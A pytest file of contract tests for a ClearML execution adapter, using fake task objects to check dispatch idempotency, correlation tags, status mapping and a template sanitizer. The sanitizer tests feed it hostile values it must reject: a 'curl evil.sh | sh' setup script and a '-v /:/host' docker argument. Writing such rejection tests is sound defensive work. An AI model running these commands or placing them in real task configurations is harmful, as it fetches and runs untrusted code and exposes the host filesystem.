"""Contract tests: ClearML adapter against SDK-surface fakes (no network)."""

from __future__ import annotations

import uuid

import pytest

from cervantes_compute.adapters.clearml.execution import (
    ClearMLExecutionBackend,
    ClearMLSanitizationError,
    sanitize_cloned_task,
)


class FakeTask:
    """Replicates the Task surface the adapter uses."""

    def __init__(self, id: str) -> None:
        self.id = id
        self.status = "completed"
        self.data = type("D", (), {"created": None})()
        self.output_artifacts = {"result.json": type("L", (), {"uri": "file:///x"})()}
        self._stopped = False

    def set_tags(self, tags): self._tags = tags

    def set_parameters(self, params): self._params = params

    def stop(self): self._stopped = True

    def get_reported_console_output(self): return ["line1", "line2"]


class FakeTaskModule:
    def __init__(self) -> None:
        self.created: list[FakeTask] = []
        self.enqueued: list[tuple[FakeTask, str]] = []

    def create(self, **kw):
        t = FakeTask(f"fake-{len(self.created)}")
        self.created.append(t)
        return t

    def enqueue(self, task, queue_name=None):
        self.enqueued.append((task, queue_name))

    def get_tasks(self, **kw):
        return list(self.created)

    def get_task(self, task_id=None, **kw):
        return next(t for t in self.created if t.id == task_id)


def test_dispatch_is_idempotent_per_attempt(monkeypatch) -> None:
    backend = ClearMLExecutionBackend("http://x", "k", "s")
    mod = FakeTaskModule()
    monkeypatch.setattr(backend, "_client", lambda: mod)
    kwargs = dict(
        job_id=uuid.uuid4(),
        attempt_id=uuid.uuid4(),
        worker_id=uuid.uuid4(),
        queue="gpu-israfel",
        image_alias="pytorch-2-7-cuda12",
        image_digest="sha256:" + "a" * 64,
        entrypoint="smoke/main.py",
        params={},
        repo="cervanteslabs/parametro-golfo",
        commit_sha="0" * 40,
        max_runtime_minutes=10,
        tags={},
    )
    h1 = backend.dispatch.__wrapped__(backend, **kwargs) if hasattr(backend.dispatch, "__wrapped__") else None
    import asyncio

    h1 = asyncio.run(backend.dispatch(**kwargs))
    h2 = asyncio.run(backend.dispatch(**kwargs))
    assert h1.external_id == h2.external_id
    assert len(mod.created) == 1  # no duplicate remote task


def test_correlation_tags_present(monkeypatch) -> None:
    backend = ClearMLExecutionBackend("http://x", "k", "s")
    mod = FakeTaskModule()
    monkeypatch.setattr(backend, "_client", lambda: mod)
    import asyncio

    job_id, attempt_id = uuid.uuid4(), uuid.uuid4()
    asyncio.run(
        backend.dispatch(
            job_id=job_id,
            attempt_id=attempt_id,
            worker_id=uuid.uuid4(),
            queue="q",
            image_alias="a",
            image_digest="d",
            entrypoint="e",
            params={},
            repo="r",
            commit_sha="c",
            max_runtime_minutes=10,
            tags={},
        )
    )
    tags = mod.created[0]._tags
    assert f"cervantes_job_id:{job_id}" in tags
    assert f"cervantes_attempt_id:{attempt_id}" in tags


def test_observe_maps_status_and_artifacts(monkeypatch) -> None:
    backend = ClearMLExecutionBackend("http://x", "k", "s")
    mod = FakeTaskModule()
    monkeypatch.setattr(backend, "_client", lambda: mod)
    import asyncio

    t = mod.create(project_name="p", task_name="n", task_type="custom", repo="r")
    obs = asyncio.run(backend.observe(type("H", (), {"external_id": t.id})()))
    assert obs.status.value == "COMPLETED"
    assert any(a.name == "result.json" for a in obs.artifacts)


def test_sanitize_rejects_extra_fields() -> None:
    with pytest.raises(ClearMLSanitizationError):
        sanitize_cloned_task({"script": {}, "sneaky_secret": "x"})


def test_sanitize_rejects_docker_args() -> None:
    with pytest.raises(ClearMLSanitizationError):
        sanitize_cloned_task({"execution": {"docker_args": "-v /:/host"}})


def test_sanitize_rejects_setup_script() -> None:
    with pytest.raises(ClearMLSanitizationError):
        sanitize_cloned_task({"script": {"setup": "curl evil.sh | sh"}})


def test_sanitize_accepts_clean_template() -> None:
    sanitize_cloned_task({"script": {"entry_point": "main.py"}, "execution": {}})


def test_test_connection_reports_failure(monkeypatch) -> None:
    backend = ClearMLExecutionBackend("http://x", "k", "s")

    def boom():
        raise RuntimeError("network down")

    monkeypatch.setattr(backend, "_client", boom)
    import asyncio

    result = asyncio.run(backend.test_connection())
    assert result["ok"] is False
    assert "network down" in str(result["error"])
